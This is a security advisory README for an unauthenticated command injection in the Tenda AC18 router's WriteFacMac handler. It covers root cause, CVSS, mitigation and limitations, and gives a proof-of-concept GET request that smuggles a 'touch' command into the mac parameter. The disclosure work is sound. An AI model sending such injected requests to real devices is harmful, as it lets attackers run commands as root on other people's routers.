# Tenda AC18 — Pre-Authentication Command Injection in `WriteFacMac` (`mac`)

| Field | Value |
|---|---|
| **Product** | Tenda AC18 (AC1900 wireless router) |
| **Firmware** | V15.03.05.19(6318) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-78 — Improper Neutralization of Special Elements used in an OS Command |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **8.8 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Command injection into `cfm mac <value>` executed by root httpd |
| **Status** | Confirmed at the sink (fixture: vendor httpd, `doSystemCmd` intercepted to log format + argument) |
| **CVE ID** | *Prepared — VulDB submission blocked by rate limit* |
| **Disclosure** | Public advisory (this repository) |

> **Fixture note.** Vendor `httpd` under `qemu-arm-static`; `doSystemCmd`
> (`libcommon 0x45ac`, `vsnprintf` + `system()`) is intercepted by a GOT shim that logs
> the format string and arguments but does not execute the formatted command.
>
> **Prior art.** CVE-2024-10697 (Tenda AC6) and CVE-2024-42634 (Tenda AC9) cover the
> same `WriteFacMac`/`cfm mac` handler on other models; no exact entry for AC18
> V15.03.05.19 was found.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/writefacmac_injection.py` | Sends the pre-auth request |
| `evidence/terminal-writefacmac.png` | Terminal capture of the intercepted sink call |

---

## 1. Summary

`/goform/WriteFacMac/x.jpg` is reachable without a session cookie. The handler reads
`mac` with `websGetVar` and passes it to `doSystemCmd("cfm mac %s", mac)` without
validating the MAC format or escaping shell metacharacters. `doSystemCmd` formats the
string and calls `system()`, so the injected command runs as root.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `WriteFacMac` |
| Sink | `doSystemCmd` (`libcommon 0x45ac`) → `system()` |
| Format string | `cfm mac %s` |

## 3. Proof of concept

```
GET /goform/WriteFacMac/x.jpg?mac=00:11:22:33:44:55;touch /tmp/ac18-facmac;
```

Intercepted call:

```
cfm mac %s|00:11:22:33:44:55;touch /tmp/ac18-facmac;|
```

On the real device the formatted command is
`cfm mac 00:11:22:33:44:55;touch /tmp/ac18-facmac;` and `/bin/sh -c` executes the
injected `touch`.

## 4. Impact

- Unauthenticated command injection in the root httpd context.
- Read files, change configuration, start/stop services.
- Execution of the formatted command was not performed by the fixture shim.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: validate `mac` strictly (six hex octets), escape shell quoting,
  and require authentication for `WriteFacMac`.

## 6. Evidence and limitations

- Dynamic: `doSystemCmd` interception shows the attacker string as the `%s` argument.
- The request returned `000` because the handler exits/crashes after the sink call in
  the fixture; the sink call itself was logged before that.
- The shim logs but does not execute; the `system()` hop is the analysed library
  behaviour, not re-executed.
- Not exercised: physical hardware, WAN-side reachability.

## 7. Timeline

- 2026-12-02 — reproduced at the sink; advisory prepared.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/terminal-writefacmac.png)

*Figure 1 — `doSystemCmd` interception: `cfm mac %s` receives the injected string.*

![Figure 2](evidence/vendor-01-product-page.png)

*Figure 2 — Tenda official page (Tenda官网-AC18产品页-型号AC18).*

![Figure 3](evidence/vendor-02-download-center.png)

*Figure 3 — Tenda official page (Tenda官网-下载中心-搜索AC18-版本V15).*

![Figure 4](evidence/vendor-03-firmware-detail.png)

*Figure 4 — Tenda official page (Tenda官网-AC18下载详情页-版本V15).*

